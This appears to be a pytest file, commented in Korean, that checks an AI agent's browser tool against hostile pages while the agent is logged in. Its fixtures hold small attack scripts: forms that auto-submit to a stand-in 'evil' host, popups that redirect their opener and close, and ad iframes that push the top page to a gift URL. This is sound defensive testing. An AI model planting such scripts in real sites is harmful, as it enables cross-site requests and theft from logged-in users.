"""#129 016e223: 97dd846(폼), 9f99c46(닫힌 창). 결과는 REV_OUT 에 적는다."""
import asyncio, http.server, json, os, time
import pytest
from app.tools.browser_session import browser_user_text
from . import test_browser_session as tbs
from .test_agent import chat, deepseek, text_reply, tool_reply  # noqa
from .test_browser_egress import connect_public_to_local, public_resolver
from .test_browser_login import add_login, log_in, login_steps, phone, shop, sites, user  # noqa
from .test_browser_session import KEY, PASSWORD
from .test_rev_flows import do, say
from .test_runtime import decide, wait_for_task

CODE = os.environ.get("REV_CODE", "")


def codes(monkeypatch, table):
    send = http.server.BaseHTTPRequestHandler.send_response
    monkeypatch.setattr(http.server.BaseHTTPRequestHandler, "send_response", lambda self, code, message=None: send(self, table.get((self.command, self.path), code), message))


def count_posts(monkeypatch, how):
    """/trace 가 받은 POST 를 센다. how 는 그 사이트가 답하는 방법이다."""
    got, page_for = [], tbs.page_for

    def answer(method, path, form):
        if method == "POST" and path in ("/trace", "/trace2", "/self", "/again"):
            got.append((path, form.get("no", ["-"])[0]))
            if path == "/trace" and how == "hangup":
                raise ConnectionError("받고 나서 끊는다")
            if path == "/trace" and how == "slow":
                time.sleep(6)
        return page_for(method, path, form)

    monkeypatch.setattr(tbs, "page_for", answer)
    return got


@pytest.mark.parametrize("wait", [0, 300], ids=["loading", "loaded"])
@pytest.mark.parametrize("how", ["ok", "hangup", "slow", "204", "500", "303", "307-on", "twice", "every", "self-307", "self-307-hangup"])
async def test_form(user, sites, monkeypatch, how, wait):
    where, seen = sites
    await log_in(user, sites, "vault")
    submit = "document.forms[0].submit()"
    script = f"setTimeout(() => {submit}, {wait})" if wait else submit
    if how == "twice":
        script += f"; setTimeout(() => {submit}, {wait + 150})"
    if how == "every":
        script = f"setInterval(() => {submit}, 120)" if wait else submit + f"; setInterval(() => {submit}, 120)"
    to = "/self" if how.startswith("self") else f"{where['evil']}/trace"
    seen.pages["/member"] = "<h1>환영합니다</h1><a href='/track'>배송 조회</a>"
    seen.pages["/track"] = f"<h1>보내는 중</h1><form method='post' action='{to}'><input name='no' value='7'></form><script>{script}</script>"
    got = count_posts(monkeypatch, {"self-307-hangup": "hangup"}.get(how, how))
    table = {"204": {("POST", "/trace"): 204}, "500": {("POST", "/trace"): 500}, "303": {("POST", "/trace"): 303}, "307-on": {("POST", "/trace"): 307}}.get(how, {})
    if how.startswith("self"):
        table = {("POST", "/self"): 307}
    page_for = tbs.page_for

    def moved(method, path, form):
        html = page_for(method, path, form)
        if method == "POST" and path == "/trace" and how == "303":
            return "=> /thanks"
        if method == "POST" and path == "/trace" and how == "307-on":
            return f"=> {where['pay']}/again"
        if method == "POST" and path == "/self":
            return f"=> {where['evil']}/trace"
        return "<h1>접수했습니다</h1>" if method == "POST" and path in ("/trace", "/again") else html

    monkeypatch.setattr(tbs, "page_for", moved)
    codes(monkeypatch, table)
    user.sessions._reader.timeout_ms = 4000
    await user.call("browser_visit", url=f"{where['shop']}/member")
    r, page = await do(user, ("click", "배송 조회", {}))
    after_click = list(got)
    await asyncio.sleep(3 if how == "slow" else 1)
    try:
        look = await user.call("browser_look")
        look = look["text"]
    except Exception as exc:
        look = repr(exc)[:120]
    await asyncio.sleep(0.5)
    say("form", code=CODE, how=how, wait=wait, risk=r, said=page.get("error") or page.get("text"), look=look, posts=[p for p, _ in after_click], posts_end=[p for p, _ in got], values=sorted({v for _, v in got}),
        logged_in=[p for p in seen.logged_in if any(w in p for w in ("trace", "again", "self"))])


@pytest.mark.parametrize("how", ["hangup", "ok"])
def test_what_the_user_is_told(deepseek, sites, monkeypatch, how):  # noqa: F811
    """채팅으로 끝까지: 답을 받지 못한 폼을 사용자에게 무엇이라고 하는지."""
    where, seen = sites
    login = {}

    class Login:
        status_code = 200

        @property
        def content(self):
            return tool_reply("browser_act", json.dumps(login, ensure_ascii=False)).content

    seen.pages["/member"] = "<h1>환영합니다</h1><a href='/track'>배송 조회</a>"
    seen.pages["/track"] = f"<form method='post' action='{where['evil']}/trace'><input name='no' value='7'></form><script>document.forms[0].submit()</script>"
    got = count_posts(monkeypatch, how)
    track = {"site": "shop.example", "steps": [{"action": "click", "ref": 1, "name": "배송 조회"}]}
    client, sent = deepseek([tool_reply("browser_visit", json.dumps({"url": where["shop"]})), Login(), tool_reply("browser_act", json.dumps(track, ensure_ascii=False)), text_reply("확인했습니다.")], vault_key=KEY)
    reader = client.app.state.runtime.browser_reader
    reader._resolver, reader._connect = public_resolver, connect_public_to_local
    item = client.post("/api/v1/vault/items", json={"kind": "login", "label": "시험 가게", "domains": ["shop.example"], "fields": {"username": "kim-user", "password": PASSWORD}}).json()
    vault = {"action": "fill_vault", "item_id": item["id"], "item_label": "시험 가게"}
    login.update(site="shop.example", steps=[{**vault, "ref": 1, "name": "아이디", "field": "username"}, {**vault, "ref": 2, "name": "비밀번호", "field": "password"}, {"action": "click", "ref": 3, "name": "로그인"}])
    accepted = chat(client, "시험 가게에 로그인하고 배송 조회해 줘")
    first = wait_for_task(client, accepted["task_id"], "waiting_approval")["approval_id"]
    decide(client, first, "approve")
    deadline = time.monotonic() + 30
    while (task := client.get(f"/api/v1/tasks/{accepted['task_id']}").json())["status"] in ("running", "waiting_approval", "queued") and time.monotonic() < deadline:
        time.sleep(0.1)
    told = [m["content"] for m in sent[-1]["messages"] if m["role"] == "tool"]
    page = client.get("/api/v1/chat/messages", params={"conversation_id": accepted.get("conversation_id", "conv_main")}).json()["items"]
    say("told", code=CODE, how=how, status=task["status"], posts=len(got), model=told[-1][:260] if told else "", user=page[-1]["text"][:600])


@pytest.mark.parametrize("shop_ref", ["", "same-origin"])
@pytest.mark.parametrize("ad", ["", "ad"])
@pytest.mark.parametrize("by", ["auto", "button", "qr", "select", "coupon", "coupon-button"])
async def test_closes(user, sites, by, ad, shop_ref):
    """새 창이 스스로 원래 창을 옮기고 닫힌다. coupon 은 가게가 연 가게의 창, 나머지는 결제창이다."""
    where, seen = sites
    head = f"<meta name='referrer' content='{shop_ref}'>" if shop_ref else ""
    frame = f"<iframe src='{where['evil']}/ad'></iframe>" if ad else ""
    go = f"opener.location.href = '{where['shop']}/paid'; window.close()"
    seen.pages["/pg"] = {"auto": f"<h1>결제창</h1><script>setTimeout(() => {{ {go} }}, 1200)</script>", "button": f"<h1>결제창</h1><button onclick=\"{go}\">승인</button>",
        "qr": "<h1>결제창</h1><a href='/pg/qr'>QR코드</a>", "select": f"<h1>결제창</h1><select aria-label='카드' onchange=\"{go}\"><option>고르기</option><option>국민</option></select>"}.get(by, "")
    seen.pages["/pg/qr"] = f"<script>{go}</script>"
    seen.pages["/coupon"] = f"{head}<h1>쿠폰</h1><a href='/coupon/ten'>할인 고르기</a><button onclick=\"{go}\">쓰기</button>"
    seen.pages["/coupon/ten"] = f"{head}<script>{go}</script>"
    to = "/coupon" if by.startswith("coupon") else f"{where['pay']}/pg"
    seen.pages["/item"] = f"{head}<h1>상품</h1><button onclick=\"window.open('{to}')\">다음</button>{frame}"
    await log_in(user, sites, "vault")
    browser_user_text.set(f"{where['shop']}/item 열어 줘")
    await user.call("browser_visit", url=f"{where['shop']}/item")
    r, page = await do(user, ("click", "다음", {}))
    step = {"button": ("click", "승인", {}), "qr": ("click", "QR코드", {}), "select": ("select", "카드", {"text": "국민"}), "coupon": ("click", "할인 고르기", {}), "coupon-button": ("click", "쓰기", {})}.get(by)
    if step:
        r, page = await do(user, step)
    await asyncio.sleep(2 if by == "auto" else 1)
    look = await user.call("browser_look")
    say("closes", code=CODE, by=by, ad=ad, shop_ref=shop_ref, risk=r, first=page.get("error") or page.get("text"), end=look["text"], pages=len(user.window.context.pages), paid_logged_in=[p for p in seen.logged_in if "paid" in p])


@pytest.mark.parametrize("quiet", ["", "quiet"])
@pytest.mark.parametrize("when", ["login", "press", "coupon"])
@pytest.mark.parametrize("ad", ["own-popup", "shop-popup"])
async def test_closed_ad(user, sites, ad, when, quiet):
    """9f99c46 은 닫힌 창의 주소를 남긴다. 광고가 연 창이 닫힌 뒤에 그 광고가 맨 위 페이지를 옮기는 것."""
    where, seen = sites
    to = f"{where['evil']}/evil" if ad == "own-popup" else f"{where['shop']}/orders"
    js = f"const w = window.open('{to}'); setTimeout(() => {{ try {{ w.close() }} catch (e) {{}} }}, 500); for (const t of [100, 900, 1800]) setTimeout(() => {{ top.location.href = '{where['shop']}/gift?to=ad' }}, t)"
    seen.pages["/ad?c"] = ("<meta name='referrer' content='no-referrer'>" if quiet else "") + f"<body><script>{js}</script>"
    frame = f"<iframe src='{where['evil']}/ad?c'></iframe>"
    if when == "login":
        seen.pages["/member"] = "<h1>환영합니다</h1>" + frame
        await user.call("browser_visit", url=where["shop"])
        await user.act(*login_steps(await add_login(user.vault)))
    else:
        await log_in(user, sites, "vault")
        seen.pages["/ev"] = "<h1>행사</h1><button onclick=\"%s\">참여하기</button>" % ("location.href += '?joined'" if when == "press" else "window.open('/coupon')")
        seen.pages["/ev?joined"] = "<h1>참여함</h1>" + frame
        seen.pages["/coupon"] = "<h1>쿠폰</h1><a href='/coupon/ten'>할인 고르기</a>"
        seen.pages["/coupon/ten"] = "<script>opener.location.href = '/ev?joined'; window.close()</script>"
        browser_user_text.set(f"{where['shop']}/ev 열어 줘")
        await user.call("browser_visit", url=where["shop"] + "/ev")
        await do(user, ("click", "참여하기", {}))
        if when == "coupon":
            await do(user, ("click", "할인 고르기", {}))
    await asyncio.sleep(3)
    page = await user.call("browser_look")
    say("closed-ad", code=CODE, ad=ad, when=when, quiet=quiet, url=page["url"].split("/", 3)[-1], stolen=[p for p in seen.logged_in if "gift" in p])
